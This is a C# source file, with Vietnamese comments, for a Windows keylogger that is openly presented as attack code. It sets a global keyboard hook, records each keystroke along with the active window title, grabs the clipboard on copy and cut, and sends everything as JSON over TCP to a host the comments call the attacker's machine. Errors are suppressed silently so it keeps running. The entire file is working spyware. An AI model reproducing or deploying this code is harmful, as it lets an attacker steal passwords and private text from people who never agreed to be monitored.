using System;
using System.Diagnostics;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;

public class KeyLogger {
    // Hằng số cho Windows hook bàn phím mức thấp (Low-Level Keyboard Hook)
    private const int WH_KEYBOARD_LL = 13;          // Loại hook: giám sát bàn phím toàn hệ thống
    private const int WM_KEYDOWN = 0x0100;           // Thông điệp khi phím được nhấn xuống (non‑system)
    private const int WM_SYSKEYDOWN = 0x0104;        // Thông điệp phím hệ thống nhấn xuống (Alt+key, F10...)
    private const int WM_KEYUP = 0x0101;             // Thông điệp khi phím được thả ra
    private const int WM_SYSKEYUP = 0x0105;          // Thông điệp phím hệ thống thả ra

    // --- P/Invoke để sử dụng các hàm Win32 API ---

    // Đăng ký hook bàn phím
    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    // Gỡ bỏ hook
    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    // Gọi hook tiếp theo trong chuỗi (bắt buộc để các ứng dụng khác nhận được thông điệp)
    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    // Lấy handle của module hiện tại (cần cho SetWindowsHookEx)
    [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr GetModuleHandle(string lpModuleName);

    // Định nghĩa kiểu delegate cho hàm callback của hook
    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    // Lấy handle của cửa sổ đang được focus (foreground window)
    [DllImport("user32.dll", CharSet = CharSet.Auto)]
    private static extern IntPtr GetForegroundWindow();

    // Lấy tiêu đề của cửa sổ (để biết người dùng đang gõ trong ứng dụng nào)
    [DllImport("user32.dll", CharSet = CharSet.Auto)]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

    // Cấu hình kết nối đến attacker (mặc định)
    private static string attackerIP = "192.168.56.2";   // IP máy attacker (máy chủ nhận keylog)
    private static int attackerPort = 4446;              // Cổng TCP mà attacker lắng nghe

    private static LowLevelKeyboardProc _proc = HookCallback;   // Instance delegate trỏ đến hàm callback
    private static IntPtr _hookID = IntPtr.Zero;                // Handle của hook sau khi đăng ký

    // Biến theo dõi trạng thái phím Ctrl và Shift hiện tại
    private static bool ctrlDown = false;
    private static bool shiftDown = false;

    // Timer dùng để trì hoãn đọc clipboard sau khi nhấn Ctrl+C (đợi dữ liệu được sao chép)
    private static System.Windows.Forms.Timer clipboardTimer = null;
    private const int clipboardDelay = 150; // milliseconds

    /// <summary>
    /// Bắt đầu keylogger: đăng ký hook và chạy vòng lặp thông điệp (Application.Run)
    /// </summary>
    public static void Start(string ip, int port) {
        attackerIP = ip;
        attackerPort = port;
        _hookID = SetHook(_proc);           // Đăng ký hook bàn phím
        Application.Run();                  // Bắt đầu vòng lặp xử lý thông điệp Windows (giữ chương trình chạy)
    }

    /// <summary>
    /// Dừng keylogger và gỡ bỏ hook
    /// </summary>
    public static void Stop() {
        UnhookWindowsHookEx(_hookID);
    }

    /// <summary>
    /// Đăng ký hook bàn phím mức thấp bằng cách gọi SetWindowsHookEx
    /// </summary>
    private static IntPtr SetHook(LowLevelKeyboardProc proc) {
        using (Process curProcess = Process.GetCurrentProcess())
        using (ProcessModule curModule = curProcess.MainModule) {
            // Lấy module handle của assembly hiện tại và đăng ký hook cho tất cả các thread (dwThreadId = 0)
            return SetWindowsHookEx(WH_KEYBOARD_LL, proc,
                GetModuleHandle(curModule.ModuleName), 0);
        }
    }

    /// <summary>
    /// Hàm callback được gọi mỗi khi có sự kiện bàn phím (nhấn/thả phím)
    /// </summary>
    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam) {
        // Chỉ xử lý nếu nCode >= 0 (hợp lệ)
        if (nCode >= 0) {
            // Đọc mã phím ảo (virtual key code) từ lParam
            int vkCode = Marshal.ReadInt32(lParam);

            // Xác định trạng thái nhấn hay thả phím dựa vào wParam
            bool isKeyDown = (wParam == (IntPtr)WM_KEYDOWN || wParam == (IntPtr)WM_SYSKEYDOWN);
            bool isKeyUp = (wParam == (IntPtr)WM_KEYUP || wParam == (IntPtr)WM_SYSKEYUP);

            // Cập nhật trạng thái Ctrl và Shift (theo dõi toàn cục)
            if (vkCode == (int)Keys.LControlKey || vkCode == (int)Keys.RControlKey) {
                ctrlDown = isKeyDown;   // ctrlDown true khi nhấn xuống, false khi thả
            }
            if (vkCode == (int)Keys.LShiftKey || vkCode == (int)Keys.RShiftKey) {
                shiftDown = isKeyDown;
            }

            // Chỉ xử lý sự kiện nhấn phím (bỏ qua thả phím)
            if (isKeyDown) {
                // --- Xử lý clipboard: nếu người dùng nhấn Ctrl+C, Ctrl+X, Ctrl+Insert ---
                if (ctrlDown && (vkCode == (int)Keys.C || vkCode == (int)Keys.X || vkCode == (int)Keys.Insert)) {
                    // Hủy timer trước đó nếu có, tránh nhiều timer cùng chạy
                    if (clipboardTimer != null) {
                        clipboardTimer.Stop();
                        clipboardTimer.Dispose();
                    }
                    // Tạo timer mới để đợi một khoảng thời gian nhỏ (150ms) rồi mới đọc clipboard,
                    // đảm bảo dữ liệu đã được đưa vào clipboard sau khi hệ thống xử lý xong thao tác copy/cut.
                    clipboardTimer = new System.Windows.Forms.Timer();
                    clipboardTimer.Interval = clipboardDelay;
                    clipboardTimer.Tick += (sender, args) => {
                        clipboardTimer.Stop();
                        string clipboardText = ReadClipboard();
                        if (!string.IsNullOrEmpty(clipboardText)) {
                            // Gửi dữ liệu clipboard dưới dạng JSON
                            string json = "{\"time\":\"" + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss.fff") +
                                          "\",\"wnd\":\"\",\"key\":\"[CLIPBOARD]\",\"shift\":false,\"clipboard\":\"" +
                                          JsonEscape(clipboardText) + "\"}";
                            SendData(json);
                        }
                    };
                    clipboardTimer.Start();
                    // Tiếp tục cho phép sự kiện phím lan truyền để copy/cut hoạt động bình thường
                }

                // Lấy thông tin cửa sổ hiện tại (tiêu đề cửa sổ)
                IntPtr hWnd = GetForegroundWindow();
                StringBuilder sb = new StringBuilder(256);
                GetWindowText(hWnd, sb, 256);
                string window = sb.ToString();

                // Lấy trạng thái Caps Lock, Num Lock
                bool caps = Control.IsKeyLocked(Keys.CapsLock);
                bool num = Control.IsKeyLocked(Keys.NumLock);

                // Chuyển mã phím thành chuỗi ký tự có ý nghĩa
                string key = KeyToStr(vkCode, shiftDown, caps);

                // Nếu phím tạo ra một ký tự hợp lệ (không null), gửi đi
                if (!string.IsNullOrEmpty(key)) {
                    // Tạo chuỗi JSON chứa thông tin chi tiết về lần gõ phím
                    string json = "{\"time\":\"" + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss.fff") +
                                  "\",\"wnd\":\"" + JsonEscape(window) + "\",\"key\":\"" + JsonEscape(key) +
                                  "\",\"shift\":" + shiftDown.ToString().ToLower() +
                                  ",\"caps\":" + caps.ToString().ToLower() +
                                  ",\"num\":" + num.ToString().ToLower() + "}";
                    SendData(json);
                }
            }
        }
        // Luôn gọi CallNextHookEx để các hook khác (và hệ thống) tiếp tục nhận sự kiện
        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }

    /// <summary>
    /// Đọc nội dung văn bản từ clipboard (nếu có), trả về null nếu thất bại
    /// </summary>
    private static string ReadClipboard() {
        try {
            if (Clipboard.ContainsText()) {
                return Clipboard.GetText(TextDataFormat.Text);
            }
        } catch { }
        return null;
    }

    /// <summary>
    /// Gửi chuỗi dữ liệu (đã mã hóa UTF-8) đến máy chủ attacker qua TCP
    /// </summary>
    private static void SendData(string data) {
        try {
            using (TcpClient client = new TcpClient()) {
                client.Connect(attackerIP, attackerPort);
                using (NetworkStream stream = client.GetStream()) {
                    byte[] bytes = Encoding.UTF8.GetBytes(data + "\n");
                    stream.Write(bytes, 0, bytes.Length);
                }
            }
        } catch { } // Nuốt lỗi để tránh làm hỏng hook nếu không kết nối được attacker
    }

    /// <summary>
    /// Escape chuỗi để nhúng an toàn vào JSON (xử lý ký tự backslash và dấu ngoặc kép)
    /// </summary>
    private static string JsonEscape(string s) {
        if (s == null) return "";
        return s.Replace("\\", "\\\\").Replace("\"", "\\\"");
    }

    /// <summary>
    /// Chuyển đổi virtual key code (vk) thành chuỗi ký tự hiển thị,
    /// dựa trên trạng thái Shift, Caps Lock (đối với bàn phím US).
    /// Trả về null nếu phím không cần ghi log (Ctrl, Shift, Alt, Caps Lock...).
    /// </summary>
    private static string KeyToStr(int vk, bool shift, bool caps) {
        try {
            Keys key = (Keys)vk;
            switch (key) {
                // --- Bỏ qua các phím modifier và khóa đặc biệt ---
                case Keys.ControlKey: case Keys.LControlKey: case Keys.RControlKey:
                case Keys.ShiftKey: case Keys.LShiftKey: case Keys.RShiftKey:
                case Keys.Menu: case Keys.LMenu: case Keys.RMenu:           // Alt
                case Keys.Capital: case Keys.NumLock: case Keys.Scroll:     // Caps Lock, Num Lock, Scroll Lock
                    return null;

                // --- Các phím điều khiển có nhãn đặc biệt (không phụ thuộc Shift) ---
                case Keys.Return: return "[ENTER]";
                case Keys.Tab: return "[TAB]";
                case Keys.Space: return "[SPACE]";
                case Keys.Back: return "[BACKSPACE]";
                case Keys.Delete: return "[DELETE]";
                case Keys.Insert: return "[INSERT]";
                case Keys.Home: return "[HOME]";
                case Keys.End: return "[END]";
                case Keys.PageUp: return "[PAGEUP]";
                case Keys.PageDown: return "[PAGEDOWN]";
                case Keys.Up: return "[UP]";
                case Keys.Down: return "[DOWN]";
                case Keys.Left: return "[LEFT]";
                case Keys.Right: return "[RIGHT]";
                case Keys.Escape: return "[ESC]";
                case Keys.PrintScreen: return "[PRINTSCREEN]";
                case Keys.LWin: case Keys.RWin: return "[WIN]";
                case Keys.Apps: return "[APPS]";      // Phím Menu ngữ cảnh

                // --- Chữ cái A-Z: xử lý Caps Lock XOR Shift ---
                case Keys.A: case Keys.B: case Keys.C: case Keys.D: case Keys.E:
                case Keys.F: case Keys.G: case Keys.H: case Keys.I: case Keys.J:
                case Keys.K: case Keys.L: case Keys.M: case Keys.N: case Keys.O:
                case Keys.P: case Keys.Q: case Keys.R: case Keys.S: case Keys.T:
                case Keys.U: case Keys.V: case Keys.W: case Keys.X: case Keys.Y:
                case Keys.Z:
                    // Nếu Caps Lock bật và Shift không được giữ -> chữ hoa; 
                    // Caps Lock bật + Shift -> chữ thường; Shift bật + Caps Lock tắt -> chữ hoa
                    bool upper = caps ^ shift;
                    return upper ? key.ToString().ToUpper() : key.ToString().ToLower();

                // --- Hàng phím số: trả về ký tự số hoặc ký tự đặc biệt nếu Shift được giữ ---
                case Keys.D0: return shift ? ")" : "0";
                case Keys.D1: return shift ? "!" : "1";
                case Keys.D2: return shift ? "@" : "2";
                case Keys.D3: return shift ? "#" : "3";
                case Keys.D4: return shift ? "$" : "4";
                case Keys.D5: return shift ? "%" : "5";
                case Keys.D6: return shift ? "^" : "6";
                case Keys.D7: return shift ? "&" : "7";
                case Keys.D8: return shift ? "*" : "8";
                case Keys.D9: return shift ? "(" : "9";

                // --- Các phím ký tự khác (bàn phím US) ---
                case Keys.OemMinus:      return shift ? "_" : "-";          // - và _
                case Keys.Oemplus:       return shift ? "+" : "=";          // = và +
                case Keys.OemOpenBrackets: return shift ? "{" : "[";        // [ và {
                case Keys.OemCloseBrackets: return shift ? "}" : "]";       // ] và }
                case Keys.OemPipe:       return shift ? "|" : "\\";         // \ và |
                case Keys.OemSemicolon:  return shift ? ":" : ";";          // ; và :
                case Keys.OemQuotes:     return shift ? "\"" : "'";         // ' và "
                case Keys.Oemcomma:      return shift ? "<" : ",";          // , và <
                case Keys.OemPeriod:     return shift ? ">" : ".";          // . và >
                case Keys.OemQuestion:   return shift ? "?" : "/";          // / và ?
                case Keys.Oemtilde:      return shift ? "~" : "`";          // ` và ~

                // --- Bàn phím số (NumPad) – trả về ký tự số cố định ---
                case Keys.NumPad0: return "0";
                case Keys.NumPad1: return "1";
                case Keys.NumPad2: return "2";
                case Keys.NumPad3: return "3";
                case Keys.NumPad4: return "4";
                case Keys.NumPad5: return "5";
                case Keys.NumPad6: return "6";
                case Keys.NumPad7: return "7";
                case Keys.NumPad8: return "8";
                case Keys.NumPad9: return "9";
                case Keys.Decimal: return ".";          // Dấu chấm thập phân
                case Keys.Add: return "[NUMPAD+]";
                case Keys.Subtract: return "[NUMPAD-]";
                case Keys.Multiply: return "[NUMPAD*]";
                case Keys.Divide: return "[NUMPAD/]";

                // --- Phím chức năng (F1-F12) ---
                case Keys.F1: case Keys.F2: case Keys.F3: case Keys.F4:
                case Keys.F5: case Keys.F6: case Keys.F7: case Keys.F8:
                case Keys.F9: case Keys.F10: case Keys.F11: case Keys.F12:
                    return "[" + key.ToString().ToUpper() + "]";

                // Mặc định: trả về tên phím trong ngoặc vuông (dự phòng)
                default:
                    return "[" + key.ToString().ToUpper() + "]";
            }
        } catch {
            return null;
        }
    }
}
